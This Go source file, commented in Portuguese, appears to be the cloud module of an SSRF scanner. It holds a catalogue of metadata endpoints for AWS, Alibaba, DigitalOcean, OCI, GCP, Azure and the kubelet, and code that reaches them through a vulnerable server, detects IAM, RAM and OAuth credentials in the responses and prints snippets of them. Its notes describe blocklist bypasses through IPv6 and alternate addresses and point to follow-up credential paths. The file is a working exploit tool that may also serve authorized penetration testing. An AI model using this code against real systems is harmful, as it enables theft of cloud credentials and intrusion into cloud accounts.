package main

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"os"
	"strings"
)

type alvoCloud struct {
	nuvem  string
	nome   string
	url    string
	marcas []string
	sev    string
	nota   string
}

var catalogoCloud = []alvoCloud{
	{"aws", "identidade da instância", "http://169.254.169.254/latest/dynamic/instance-identity/document",
		[]string{"accountId", "instanceId"}, "high",
		"IMDSv1 acessível: conta, região e instância expostas. Tente as credenciais IAM em /latest/meta-data/iam/security-credentials/<role>."},
	{"aws", "listagem de credenciais IAM", "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
		[]string{"AccessKeyId", "SecretAccessKey", "Token"}, "crit",
		"credenciais IAM temporárias servidas pelo IMDSv1 — chave, segredo e token de sessão."},
	{"aws", "IMDS por IPv6", "http://[fd00:ec2::254]/latest/dynamic/instance-identity/document",
		[]string{"accountId", "instanceId"}, "high",
		"o mesmo IMDS pela ponta IPv6 (fd00:ec2::254), que blocklist fixada em 169.254.x.x não pega."},

	{"alibaba", "credenciais RAM", "http://100.100.100.200/latest/meta-data/ram/security-credentials/",
		[]string{"AccessKeyId", "SecurityToken"}, "crit",
		"credenciais RAM da Alibaba pelo 100.100.100.200 — blocklist de 169.254 não cobre."},
	{"alibaba", "identidade", "http://100.100.100.200/latest/dynamic/instance-identity/document",
		[]string{"instance-id", "region-id"}, "high", "metadados da Alibaba acessíveis."},

	{"digitalocean", "metadados do droplet", "http://169.254.169.254/metadata/v1.json",
		[]string{"droplet_id", "user_data"}, "high",
		"metadados do droplet, incluindo user_data (que costuma trazer segredo de provisionamento)."},

	{"oci", "instância (v1)", "http://169.254.169.254/opc/v1/instance/",
		[]string{"compartmentId", "availabilityDomain"}, "high", "metadados OCI pela API v1, que não exige cabeçalho."},

	{"gcp", "token legado (v1beta1)", "http://169.254.169.254/computeMetadata/v1beta1/instance/service-accounts/default/token?alt=json",
		[]string{"access_token", "token_type"}, "crit",
		"token OAuth da service account pela API legada v1beta1 (sem cabeçalho) — só em instâncias antigas que não desligaram o legado."},

	{"k8s", "kubelet read-only", "http://127.0.0.1:10255/pods",
		[]string{"PodList", "namespace"}, "high", "porta somente-leitura do kubelet: lista pods, namespaces e, às vezes, segredos montados."},

	{"gcp", "metadados (precisa de cabeçalho)", "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token",
		[]string{"Metadata-Flavor"}, "med",
		"o IMDS do GCP está ALCANÇÁVEL: ele respondeu exigindo 'Metadata-Flavor: Google'. Falta um SSRF que repasse cabeçalho para extrair o token."},
	{"azure", "IMDS (precisa de cabeçalho)", "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
		[]string{"Metadata"}, "med",
		"o IMDS do Azure está ALCANÇÁVEL: respondeu exigindo o cabeçalho 'Metadata: true'. Falta um SSRF que repasse cabeçalho."},
}

func nonceHex(n int) string {
	b := make([]byte, n)
	rand.Read(b)
	return hex.EncodeToString(b)
}

func (s *scanner) probeCloud(ctx context.Context, innerURL string) probeResult {
	rep := strings.NewReplacer("URL", innerURL)
	return s.probeReplacer(ctx, rep)
}

func detecta(corpo string, marcas []string) bool {
	for _, m := range marcas {
		if !strings.Contains(corpo, m) {
			return false
		}
	}
	return true
}

func (s *scanner) varrerCloud(ctx context.Context) {
	junk := "http://169.254.169.254/hcp-" + nonceHex(8)
	base := s.probeCloud(ctx, junk)
	if base.err == nil {
		fmt.Fprintf(os.Stderr, "[*] baseline cloud (metadado inexistente): status %d, %d bytes\n", base.status, base.length)
	}
	fmt.Fprintf(os.Stderr, "[*] modo cloud: %d endpoints de metadados\n", len(catalogoCloud))
	for _, alvo := range catalogoCloud {
		if ctx.Err() != nil {
			return
		}
		r := s.probeCloud(ctx, alvo.url)
		if s.o.verbose {
			fmt.Fprintf(os.Stderr, "    %-12s %-30s -> status %d, %d bytes, %v\n", alvo.nuvem, alvo.nome, r.status, r.length, r.err)
		}
		if r.err != nil {
			continue
		}
		hit := detecta(r.body, alvo.marcas)
		if !hit {
			if base.err == nil && r.status == 200 && r.hash != base.hash && s.o.showAll {
				fmt.Fprintf(os.Stderr, "    [?] %s/%s difere da baseline (status 200) mas sem as marcas — verifique à mão\n", alvo.nuvem, alvo.nome)
			}
			continue
		}
		snippet := strings.Join(strings.Fields(r.body), " ")
		if len(snippet) > 200 {
			snippet = snippet[:200]
		}
		f := finding{Host: alvo.nuvem, Port: 0, Evidence: alvo.nome + ": " + alvo.nota,
			Status: r.status, Length: r.length, Snippet: snippet}
		s.mu.Lock()
		s.hits = append(s.hits, f)
		s.mu.Unlock()
		if !jsonOut {
			fmt.Printf("[+] %-12s %-28s  %s\n", alvo.nuvem, alvo.nome, alvo.nota)
			fmt.Printf("        %s\n", snippet)
		}
		emit("finding", evt{
			"ftype": "ssrf-cloud-metadata", "sev": alvo.sev,
			"title": fmt.Sprintf("SSRF alcança metadados de %s: %s", alvo.nuvem, alvo.nome),
			"nuvem": alvo.nuvem, "url": alvo.url, "detail": alvo.nota,
			"status": r.status, "snippet": snippet,
		})
	}
}
